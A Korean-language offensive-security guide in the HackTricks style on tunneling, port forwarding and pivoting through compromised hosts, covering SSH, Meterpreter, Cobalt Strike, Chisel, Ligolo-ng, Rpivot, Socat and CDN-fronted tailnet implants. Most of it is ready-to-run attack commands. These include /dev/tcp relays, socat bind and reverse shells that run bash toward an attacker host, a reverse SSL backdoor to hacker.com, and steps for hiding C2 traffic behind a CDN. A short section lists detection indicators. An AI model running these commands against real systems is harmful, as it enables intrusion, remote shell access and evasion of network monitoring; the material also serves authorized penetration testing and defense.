# Tunneling and Port Forwarding

{{#include ../banners/hacktricks-training.md}}

로컬 HTTP 또는 TCP 서비스를 public relay를 통해 공개하려면 [로컬 서비스를 인터넷에 노출하기](expose-local-to-the-internet.md)를 참조하세요. 이 장에서는 호스트 간 forwarding과 pivoting을 다룹니다.

## Nmap tip

> [!WARNING]
> Nmap의 proxy 지원은 TCP 연결로 제한되며 ping, port 또는 OS-detection scan에는 영향을 주지 않습니다. scanner가 SOCKS proxy 뒤에 있으면 **host discovery를 비활성화**(`-Pn`)하고 **TCP connect scan**(`-sT`)을 사용하세요.<sup>[[5]](#references)</sup>

## **Bash**

**Host -> Jump -> InternalA -> InternalB**

마지막 명령은 Evil-WinRM의 `-u` 및 `-i` 옵션을 사용해 계정과 WinRM 호스트를 지정합니다. 기본 WinRM port는 5985입니다.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH는 암호화된 채널을 통해 X11 연결, 임의의 TCP 포트, Unix 도메인 소켓을 포워딩할 수 있습니다.<sup>[[6]](#references)</sup>

SSH 그래픽 연결(X)

`-Y`는 신뢰된 X11 포워딩을 활성화하고, `-C`는 포워딩되는 데이터의 압축을 요청합니다.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### Remote Port2Port

SSH Server에서 새 포트 열기 --> Other port

Remote (`-R`) forwarding은 SSH server에서 수신 대기하고 로컬 측에 연결합니다. 명시적인 bind address는 해당 listener에 연결할 수 있는 인터페이스를 제어합니다.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

로컬 포트 --> 침해된 호스트 (SSH) --> Third_box:Port

로컬 (`-L`) 포워딩은 클라이언트에서 수신 대기하고 SSH 서버 측에서 대상으로 연결합니다.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### Port2hostnet (proxychains)

로컬 포트 --> 침해된 호스트 (SSH) --> 어디든

Dynamic (`-D`) 포워딩은 연결이 원격 측에서 열리는 로컬 SOCKS4/SOCKS5 listener를 생성합니다.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### ProxyJump를 사용한 Multi-hop

`-J`/`ProxyJump`는 쉼표로 구분된 하나 이상의 jump host를 통해 대상에 연결합니다. 포워딩 옵션은 최종 SSH 연결에 적용되므로, 아래 SOCKS 리스너는 첫 번째 bastion이 아니라 `internal-target`에서 목적지에 연결합니다. 이렇게 하면 jump host에 로그인한 뒤 그곳에서 두 번째 SSH 클라이언트를 실행할 필요가 없습니다.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

점프 머신별 옵션은 `~/.ssh/config`에 설정해야 합니다. 대상 호스트에 적용하려는 명령줄 설정은 중간 호스트에 자동으로 적용되지 않습니다.<sup>[[6]](#references)</sup>

### Reverse Port Forwarding

내부 호스트에서 DMZ를 거쳐 내 호스트로 reverse shells을 받는 데 유용합니다:

서버의 `GatewayPorts` 설정은 원격 포워딩이 loopback 외부에 바인딩될 수 있는지 제어하며, 기본값은 `no`입니다.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### VPN-Tunnel

이 root 기반 예제는 양쪽 호스트에 tunnel 장치를 생성합니다. 서버에서 tun forwarding을 허용해야 하며, 선택한 계정은 tun 장치에 액세스할 수 있어야 합니다. 여기서 `root` 계정을 사용하는 한 가지 방법은 `PermitRootLogin yes`를 설정하는 것입니다.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

서버 측에서 포워딩 활성화하기

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

클라이언트 측에 새 경로 설정

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **보안 – Terrapin Attack (CVE-2023-48795)**  
> OpenSSH 9.6에는 Terrapin의 초기 전송 무결성 공격에 대응하기 위한 strict-KEX 확장이 추가되었습니다. 가능한 경우 양쪽 피어를 모두 업데이트하고, 이전 구현에서는 포워딩된 채널이 버전만으로 보호된다고 가정하지 말고 벤더 지침을 따르세요.<sup>[[8]](#references)</sup>

## SSHUTTLE

호스트를 통해 서브네트워크로 향하는 모든 트래픽을 **ssh**로 **tunnel**할 수 있습니다.\
예를 들어, 10.10.10.0/24로 향하는 모든 트래픽을 포워딩할 수 있습니다.

`sshuttle`은 SSH를 통한 투명 프록시를 제공하며, 아래와 같이 서브네트워크와 사용자 지정 SSH 명령을 선택할 수 있습니다.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

개인 키로 연결

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploit의 `portfwd`는 로컬 및 원격 포워딩을 지원하며, SOCKS 프록시 모듈은 session routes 또는 `autoroute`와 함께 사용하도록 설계되어 있습니다. 이 예제에서는 기본적으로 포트 1080에서 수신 대기합니다.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

로컬 포트 --> 침해된 호스트(활성 세션) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

또 다른 방법:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Cobalt Strike의 Beacon은 Beacon을 통해 SOCKS4a/SOCKS5 연결을 중계할 수 있습니다. `rportfwd`는 침해된 호스트에서 바인딩하고, `rportfwd_local`은 Cobalt Strike 클라이언트에서 대상 연결을 시작합니다.<sup>[[13]](#references)[[14]](#references)</sup>

### SOCKS proxy

Beacon을 통해 트래픽을 라우팅해야 하는 인터페이스에서 Team Server의 포트를 엽니다.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> 이 경우 **port는 Team Server가 아니라 Beacon host에서 열리며**, 트래픽은 Team Server로 전송된 다음 그곳에서 지정된 host:port로 전달됩니다.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

The reverse-forwarding 매뉴얼에는 다음 동작이 설명되어 있습니다:<sup>[[14]](#references)</sup>

- Beacon의 reverse port forward는 **개별 머신 간 릴레이가 아니라 Team Server로 트래픽을 터널링하도록 설계되었습니다**.
- 트래픽은 P2P 링크를 포함해 **Beacon의 C2 트래픽 내에서 터널링됩니다**.
- 높은 포트를 사용하면 일반적으로 privileged-port 제한을 피할 수 있지만, 대상 OS 정책과 기존 리스너는 여전히 적용됩니다.

### rPort2Port local

> [!WARNING]
> 이 경우 **포트는 Team Server가 아니라 Beacon 호스트에서 열리고**, **트래픽은 Team Server가 아닌 Cobalt Strike 클라이언트로 전송된 다음**, 거기서 지정된 host:port로 전달됩니다.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## yggstack을 이용한 Yggdrasil 사용자 공간 오버레이

[Yggstack](https://github.com/yggdrasil-network/yggstack)은 TUN 인터페이스나 관리자 권한 없이 Yggdrasil의 암호화된 IPv6 mesh에 연결합니다. 오버레이로 들어오는 연결을 위한 로컬 SOCKS5 리스너와 양방향 TCP 포워딩을 제공합니다.<sup>[[64]](#references)</sup> pivot은 설정된 peer에 연결할 수 있어야 하며, 운영자 엔드포인트도 오버레이 주소에 연결하려면 mesh에 참여해야 합니다.<sup>[[65]](#references)</sup>

설정을 생성하고 연결 가능한 peer URI를 `Peers` 섹션에 추가한 다음, SOCKS 리스너 모드나 원격 포트 노출 모드를 선택합니다.<sup>[[64]](#references)[[65]](#references)</sup> 후자의 경우 `127.0.0.1:8080`에 바인딩된 서비스를 해당 노드의 Yggdrasil 주소에서 포트 `18080`으로 노출하며, 일반 인터넷에는 노출하지 않습니다. 공개 mesh에서는 다른 오버레이 노드가 노출된 서비스에 접근할 수 있으므로, peer 연결은 접근 제어 경계가 아닙니다.<sup>[[64]](#references)[[66]](#references)</sup> 아래 명령은 동일한 노드를 실행하는 서로 다른 방법입니다.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Go agent는 별도의 `yggstack` 프로세스를 실행하는 대신 userspace stack을 포함할 수 있습니다. ESET은 시작할 때마다 새 Ed25519 identity를 생성해 overlay IPv6 주소를 변경하고, 공개되는 노드 metadata를 제한하기 위해 빈 `NodeInfo`와 `NodeInfoPrivacy`를 설정하는 구현을 문서화했습니다. 이 agent는 mesh 내부의 HTTPS endpoint와 통신하고, overlay 주소를 통해 로컬 TCP listener를 노출할 수 있습니다.<sup>[[64]](#references)[[67]](#references)</sup>

overlay는 일반적인 egress 관점에서 최종 목적지를 숨길 수 있지만, peer 연결이나 직접 peer에 표시되는 source IP까지 숨기지는 못합니다. Yggdrasil은 anonymity를 제공하지 않습니다.<sup>[[66]](#references)[[67]](#references)</sup> 암호화된 transport와 anonymity의 차이는 [network privacy and anonymous connectivity](../privacy/network-privacy-and-anonymous-connectivity.md)를 참조하세요.

## Tailcat: 계정 없이 사용하는 userspace TCP forwarding

Tailcat은 Tailscale control plane 없이 Tailscale의 WireGuard/NAT-traversal/DERP data plane을 사용합니다. Tailscale 계정이나 administrator 권한이 필요하지 않으며, host route를 설치하거나 DNS를 변경하지도 않습니다. [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve)이나 프로세스 내 [BOFScale tailnet](#bofscale---cdn-fronted-in-process-tailnet)과 달리, 서버는 *tailcat address*를 별도의 채널로 공유합니다. 클라이언트는 이 주소를 사용해 원격 노드가 제공하는 포트에 연결합니다.<sup>[[62]](#references)</sup>

원격 노드의 포트 `4444`에서 이미 수신 대기 중인 TCP 서비스라면, 해당 노드에서 `serve`를 실행하고 출력된 주소를 클라이언트의 `forward`에 전달합니다. 두 번째 명령은 기본적으로 `127.0.0.1:18080`에 바인딩되므로, 일반 TCP socket만 지원하는 로컬 프로세스가 해당 loopback 포트에 연결하면 Tailcat이 트래픽을 원격 포트 `4444`로 전달합니다.<sup>[[62]](#references)</sup> 포트 번호는 Tailcat 전용이 아닙니다.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

주소에는 서버의 WireGuard public key와 현재 릴리스에서는 기본적으로 pre-shared key가 포함됩니다. 이를 credential로 취급하세요. 제한이 없는 서버는 주소를 알고 있는 peer의 접속을 허용합니다. 임시 주소는 서버가 종료되면 작동을 멈춥니다. 저장된 `default` key가 있으면 이후 실행에서 일반 `serve`가 같은 주소를 재사용하므로, 시작 메시지를 확인하고 주소가 노출될 수 있다면 `serve --allow`로 클라이언트를 제한하세요.<sup>[[62]](#references)</sup>

연결에는 direct UDP 경로나 DERP relay를 사용할 수 있습니다. 따라서 전용 C2 domain이 필요하지는 않지만, 네트워크 활동이 사라지는 것은 아닙니다.<sup>[[62]](#references)[[63]](#references)</sup>

## BOFScale - CDN을 경유하는 in-process tailnet

[BOFScale](https://github.com/NetSPI/BOFscale)은 TUN driver나 service를 설치하지 않고 수정된 Tailscale overlay를 Windows C2 implant 내부에서 실행합니다. 구성 요소는 비동기 CGo `c-shared` `tailscaled` BOF-PE, 로컬 API와 통신하는 소형 C++ BOF-PE, 그리고 비동기 `socksportfwd` TCP-to-SOCKS5 bridge의 세 가지입니다.<sup>[[53]](#references)[[54]](#references)</sup>

### CDN 호환 TS2021 및 DERP

Tailscale은 Noise 기반 TS2021 control channel과 DERP relay에 독점적인 HTTP upgrade를 사용합니다. BOFScale은 해당 byte stream을 그대로 유지하면서 RFC 6455 WebSocket으로 전달하며, `Sec-WebSocket-Protocol: ts2021` 또는 `derp`를 사용합니다. 따라서 운영자가 제어하는 Headscale/DERP origin을 표준 WebSocket upgrade만 허용하는 CDN 뒤에 둘 수 있습니다. 패치된 client는 HTTP `500` 이후 TS2021을 WebSocket으로 재시도하고, HTTP `426` 이후 DERP를 재시도하며, DERP WebSocket dialer가 host proxy 설정을 따르도록 합니다. BOF는 실패가 확인된 첫 시도를 건너뛰기 위해 `TS_DEBUG_DERP_WS_CLIENT=1`을 설정합니다.<sup>[[53]](#references)[[54]](#references)</sup>

CDN과 origin proxy는 `/ts2021` 및 `/derp`의 WebSocket upgrade를 보존하고, `/key`는 일반 HTTP로 전달해야 합니다. 또한 relay session은 무기한 열려 있을 수 있으므로 내부 read/write timeout을 비활성화해야 합니다. 제공된 Headscale 설정은 `verify_clients`를 활성화하고, 운영자의 내장 DERP map만 게시하며, Tailscale이 운영하는 relay로의 fallback을 방지하기 위해 `derp.urls`를 비워 둡니다.<sup>[[53]](#references)[[54]](#references)</sup>

### In-process daemon 및 named-pipe 제어

별도로 지정하지 않으면 BOF entry point는 `tailscaled`를 `-tun=userspace-networking`, `-state mem:`, `-no-logs-no-support` 옵션과 함께 시작한 다음 UUID 이름의 pipe를 생성합니다. Go stdout/stderr를 OS pipe를 통해 Beacon output API로 전달하므로 daemon과 Go runtime 전체는 계속 메모리에 상주하지만, state와 logs는 Tailscale directory에 기록되지 않습니다.<sup>[[53]](#references)[[54]](#references)</sup>

경량 client는 해당 pipe를 통해 Tailscale의 HTTP/1.0 로컬 API를 재현합니다. daemon의 `safesocket` 계층이 pipe client를 impersonate하므로 `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`을 사용해 pipe를 열고, `Tailscale-Cap: 125`를 전송한 뒤 로컬 API를 `up`, `down`, `status`, route advertisement 및 shutdown 작업에 매핑합니다.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> daemon에 종료를 요청한 뒤 수동으로 매핑한 Go BOF-PE를 unload하지 마세요. runtime 및 garbage collector goroutine은 loader가 매핑 해제한 메모리에서 계속 실행될 수 있습니다. `tailscaled`는 임시로 사용할 process에서 실행하고, 최종 정리 시 해당 process를 종료하세요.<sup>[[54]](#references)</sup>

### Userspace SOCKS5를 통해 host에서 시작된 트래픽 전달

수신 tailnet 연결과 광고된 subnet route는 userspace network stack 내에서 작동하지만, 침해된 host의 일반 process에는 overlay로 향하는 OS route가 없습니다. 따라서 `socksportfwd`는 피해자 측 TCP port에서 수신 대기하고, daemon의 `0.0.0.0:1080` listener와 SOCKS5 `NO AUTH` 협상을 수행한 뒤 tailnet destination으로 `CONNECT`를 요청하고 양방향으로 비동기 relay합니다. 대상이 MagicDNS name이면 `ATYP_DOMAIN`을 사용하므로 `tailscaled`가 해당 name을 resolve하며, 이를 Windows resolver에 노출하지 않습니다.<sup>[[53]](#references)[[54]](#references)</sup>

최소한의 operator 작업 흐름을 아래에 제시합니다. stock Tailscale은 이 CDN 설계를 통과할 수 없으므로 operator node와 implant 모두 패치된 binary를 사용해야 합니다.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

로컬 포워딩을 사용하면 인증을 받는 것처럼 보이는 리스너와 릴레이 도구를 분리할 수 있습니다. 머신이 침해된 호스트의 바인딩된 포트로 인증하도록 유도하고, 이를 tailnet을 통해 `ntlmrelayx`로 포워딩한 다음 AD CS, LDAP, HTTP, SMB 또는 호환되는 다른 대상으로 릴레이합니다. 취약점별 단계는 [WebDAV NTLM coercion](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) 및 [ESC8 relay to AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)를 참조하세요. BOFScale은 전송 수단일 뿐입니다.<sup>[[54]](#references)</sup>

### 탐지

단일한 약한 지표가 아니라 다음 조합을 찾아보세요. 일반적으로 Go 기반이 아닌 프로세스에서 실행되는 Go runtime, permissive SDDL `D:(A;;GA;;;WD)`이 적용된 UUID pipe, 예상치 못한 `0.0.0.0:1080` SOCKS listener, 그리고 CDN 주소로 연결되는 장시간 유지되는 TLS WebSocket입니다. TLS inspection을 수행한다면, 소유 프로세스가 승인된 `tailscaled` 서비스가 아닌 경우 `Sec-WebSocket-Protocol: derp` 또는 `ts2021`을 탐지하세요. 저장소의 `bofscale.yar` 규칙은 세 가지 BOF-PE 구성 요소 모두의 메모리 시그니처를 제공합니다.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

이 프로젝트는 `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp`, `tunnel.php`와 같은 웹 터널 엔드포인트를 제공합니다. 로컬 proxy를 시작하기 전에 지원되는 엔드포인트 하나를 업로드하세요.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

[https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)의 releases 페이지에서 다운로드할 수 있습니다.\
Chisel은 SSH로 보호되는 연결을 사용해 HTTP를 통해 TCP/UDP 트래픽을 전달합니다. 호환되는 클라이언트/서버 빌드를 사용하고 선택한 릴리스의 명령 구문을 확인하세요.<sup>[[16]](#references)</sup>

### socks

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### 포트 포워딩

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel)은 WebSocket, HTTP/2 또는 WebTransport(QUIC를 통한 HTTP/3)를 통해 정적 또는 동적 포워딩을 수행합니다. 최신 빌드는 TCP, UDP, Unix 소켓, stdio, SOCKS5, HTTP 프록시, Linux 투명 프록시 리스너를 포워딩 및 역방향 모드로 지원합니다.<sup>[[52]](#references)</sup>

### Reverse SOCKS5 pivot

공격자 시스템에서 서버를 실행하고 `-R`을 사용해 pivot이 아웃바운드로 연결되도록 합니다. 이 방향에서는 SOCKS5 리스너가 **서버**에서 생성되고, 요청된 연결은 **클라이언트/pivot** 네트워크에서 시작됩니다.<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

리버스 정적 포워딩은 같은 방향을 사용합니다. 예를 들어, 다음은 pivot이 접근할 수 있는 `10.10.10.20:445`를 공격자 측 loopback 포트 `8445`에 노출합니다:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### Egress 및 전송 세부 정보

- 명시적 HTTP proxy를 통과하려면 클라이언트에 `-p http://user:pass@proxy:8080`을 추가하세요. `curl` 같은 클라이언트에서 `socks5h://127.0.0.1:1080`을 사용하거나 애플리케이션에서 proxied DNS를 활성화하면, 내부 이름이 로컬 resolver로 유출되지 않고 터널 너머에서 해석됩니다.<sup>[[52]](#references)</sup>
- `wss://`는 TLS로 보호되는 WebSocket을 선택합니다. `https://` 클라이언트는 HTTP/2를 선택하지만, reverse proxy/CDN의 버퍼링이나 HTTP/1 변환으로 양방향 스트림이 끊기는 경우가 많습니다. 이 모드를 테스트할 때는 wstunnel server를 직접 노출하세요.<sup>[[52]](#references)</sup>
- `wts://`는 QUIC 기반 WebTransport를 선택합니다. `--enable-webtransport`(또는 `wts://` listen URL)로 server를 시작하고 수신 포트에서 UDP를 허용하세요. 이 모드는 일반적인 HTTP `CONNECT` proxy를 통과할 수 없습니다. 해당 proxy는 TCP를 전달하기 때문입니다.<sup>[[52]](#references)</sup>

> [!WARNING]
> upstream project는 내장된 self-signed certificate를 개인정보 보호 수단으로 취급하지 말라고 경고합니다. 유효한 custom certificate와 `--tls-verify-certificate`(또는 mTLS)를 사용하고, 원격 액세스가 의도된 경우가 아니라면 proxy listener를 loopback에 유지하세요. 기밀성이 중요하다면 이미 보안이 적용된 프로토콜을 터널링하세요.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ligolo-ng quickstart에서는 proxy에 TUN interface를 설정하고, agent의 certificate fingerprint를 검증하며, 터널링된 네트워크의 route를 설정하는 방법을 설명합니다.<sup>[[17]](#references)</sup>

### 터널링

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### Agent 바인딩 및 리스닝

Ligolo-ng는 프록시 측 주소로 트래픽을 전달하는 리스너를 에이전트에 추가할 수 있으며, 예약된 `240.0.0.0/4` 범위를 라우팅해 에이전트 로컬 서비스에 접근할 수 있습니다.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### 에이전트의 로컬 포트에 접근하기

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot은 피해자 측에서 reverse tunnel을 시작하고 공격자의 loopback 주소에 SOCKS4 proxy를 노출합니다. README에는 NTLM-proxy 자격 증명 및 해시 옵션도 설명되어 있습니다.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

NTLM proxy를 통한 Pivot

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat은 `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL`, `PROXY`와 같은 주소 유형을 조합합니다. 아래 예제에서는 문서화된 이러한 엔드포인트를 조합합니다.<sup>[[21]](#references)</sup>

### Bind shell

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### Reverse shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### socks를 통한 Port2Port

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### SSL Socat을 통한 Meterpreter

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

피해자의 콘솔에서 마지막 줄 대신 이 명령을 실행하면 socat의 문서화된 `PROXY` 주소 유형을 사용해 **인증되지 않은 프록시**를 통해 트래버스할 수 있습니다.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### SSL Socat 터널

**/bin/sh 콘솔**

클라이언트와 서버 양쪽에 인증서를 생성합니다.

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### Remote Port2Port

로컬 SSH 포트(22)를 공격자 호스트의 443 포트에 연결합니다.

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink는 PuTTY의 명령줄 연결 도구이며, `ssh`와 유사한 SSH 포워딩 옵션을 제공합니다.<sup>[[22]](#references)</sup>

